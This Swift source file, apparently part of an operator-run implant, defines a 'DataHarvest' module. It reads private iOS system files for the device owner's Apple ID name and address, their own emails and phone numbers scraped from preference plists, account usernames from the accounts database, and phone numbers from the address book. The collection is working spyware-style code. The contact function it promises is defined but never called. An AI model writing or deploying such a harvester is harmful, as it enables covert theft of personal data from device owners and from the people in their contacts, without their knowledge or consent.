import Foundation
import SQLite3

/// The two identity facts the operator asked for: the account's own mail and
/// number, plus the numbers in the address book. Everything else is out of
/// scope.
enum DataHarvest {
    static func summary() -> [String] {
        var lines: [String] = []
        lines.append(contentsOf: appleAccount())
        lines.append(contentsOf: identity())
        if let mail = accountsEmails(), !mail.isEmpty {
            lines.append("mail: " + mail.prefix(12).joined(separator: ","))
        }
        return lines.map { String($0.prefix(190)) }
    }

    /// The Apple ID display name and address, from the system account plist.
    static func appleAccount() -> [String] {
        let path = "/private/var/mobile/Library/Preferences/MobileMeAccounts.plist"
        guard let data = try? Data(contentsOf: URL(fileURLWithPath: path)),
              let root = try? PropertyListSerialization.propertyList(
                  from: data, options: [], format: nil
              ) as? [String: Any] else { return [] }
        var out: [String] = []
        let accounts = root["Accounts"] as? [[String: Any]] ?? []
        for account in accounts.prefix(4) {
            let display = account["DisplayName"] as? String ?? ""
            let first = account["FirstName"] as? String ?? ""
            let last = account["LastName"] as? String ?? ""
            let id = account["AccountID"] as? String ?? ""
            var name = display
            if name.isEmpty {
                name = [last, first].filter { !$0.isEmpty }
                    .joined(separator: " ")
            }
            if name.isEmpty && id.isEmpty { continue }
            out.append(
                "apple: " + [name, id].filter { !$0.isEmpty }
                    .joined(separator: " / ")
            )
        }
        return out.map { String($0.prefix(190)) }
    }

    // MARK: - own mail and number

    static func identity() -> [String] {
        let dir = "/private/var/mobile/Library/Preferences"
        let needles = [
            "mobilephone", "commcenter", "identityservices", "imservice",
            "ids", "carrier", "account", "phone",
        ]
        var emails = Set<String>()
        var phones = Set<String>()
        guard let entries = try? FileManager.default.contentsOfDirectory(
            atPath: dir
        ) else { return [] }
        for name in entries where name.hasSuffix(".plist") {
            let lower = name.lowercased()
            guard needles.contains(where: { lower.contains($0) }) else {
                continue
            }
            let full = dir + "/" + name
            guard let data = try? Data(
                contentsOf: URL(fileURLWithPath: full)
            ), let root = try? PropertyListSerialization.propertyList(
                from: data, options: [], format: nil
            ) else { continue }
            collectIdentity(root, emails: &emails, phones: &phones)
        }
        var out: [String] = []
        if !emails.isEmpty {
            out.append(
                "me-mail: " + emails.sorted().prefix(4).joined(separator: ",")
            )
        }
        if !phones.isEmpty {
            out.append(
                "me-tel: " + phones.sorted().prefix(4).joined(separator: ",")
            )
        }
        return out.map { String($0.prefix(190)) }
    }

    private static func collectIdentity(
        _ node: Any, emails: inout Set<String>, phones: inout Set<String>
    ) {
        if let text = node as? String {
            let trimmed = text.trimmingCharacters(in: .whitespacesAndNewlines)
            if trimmed.count <= 80, trimmed.contains("@"),
               !trimmed.contains(" "), trimmed.contains(".") {
                emails.insert(trimmed)
            }
            let allowed = CharacterSet(charactersIn: "+0123456789-() ")
            let digits = trimmed.filter(\.isNumber)
            if trimmed.count <= 20, digits.count >= 10, digits.count <= 13,
               trimmed.unicodeScalars.allSatisfy({ allowed.contains($0) }),
               trimmed.hasPrefix("0") || trimmed.hasPrefix("+") {
                phones.insert(trimmed)
            }
        } else if let dict = node as? [String: Any] {
            for value in dict.values {
                collectIdentity(value, emails: &emails, phones: &phones)
            }
        } else if let array = node as? [Any] {
            for value in array {
                collectIdentity(value, emails: &emails, phones: &phones)
            }
        }
    }

    // MARK: - accounts and contacts

    private static func rows(
        _ path: String, _ sql: String, column: Int32 = 0, limit: Int = 20
    ) -> [String] {
        var handle: OpaquePointer?
        guard sqlite3_open_v2(
            path, &handle, SQLITE_OPEN_READONLY, nil
        ) == SQLITE_OK, let db = handle else { return [] }
        defer { sqlite3_close(db) }
        var stmt: OpaquePointer?
        guard sqlite3_prepare_v2(db, sql, -1, &stmt, nil) == SQLITE_OK,
              let prepared = stmt else { return [] }
        defer { sqlite3_finalize(prepared) }
        var out: [String] = []
        while sqlite3_step(prepared) == SQLITE_ROW, out.count < limit {
            if let text = sqlite3_column_text(prepared, column) {
                let value = String(cString: text)
                    .trimmingCharacters(in: .whitespacesAndNewlines)
                if !value.isEmpty { out.append(value) }
            }
        }
        return out
    }

    private static func accountsEmails() -> [String]? {
        let path = "/private/var/mobile/Library/Accounts/Accounts3.sqlite"
        let values = rows(
            path,
            "SELECT ZUSERNAME FROM ZACCOUNT WHERE ZUSERNAME LIKE '%@%' LIMIT 20"
        )
        var seen = Set<String>()
        return values.filter { seen.insert($0.lowercased()).inserted }
    }

    private static func contactPhones() -> [String]? {
        let path = "/private/var/mobile/Library/AddressBook/AddressBook.sqlitedb"
        let values = rows(
            path,
            "SELECT ZADDRESS FROM ZABCDPHONENUMBER ORDER BY ROWID DESC LIMIT 30"
        )
        var seen = Set<String>()
        let clean = values.map {
            $0.replacingOccurrences(of: " ", with: "")
                .replacingOccurrences(of: "-", with: "")
        }
        return clean.filter { seen.insert($0).inserted }
    }
}
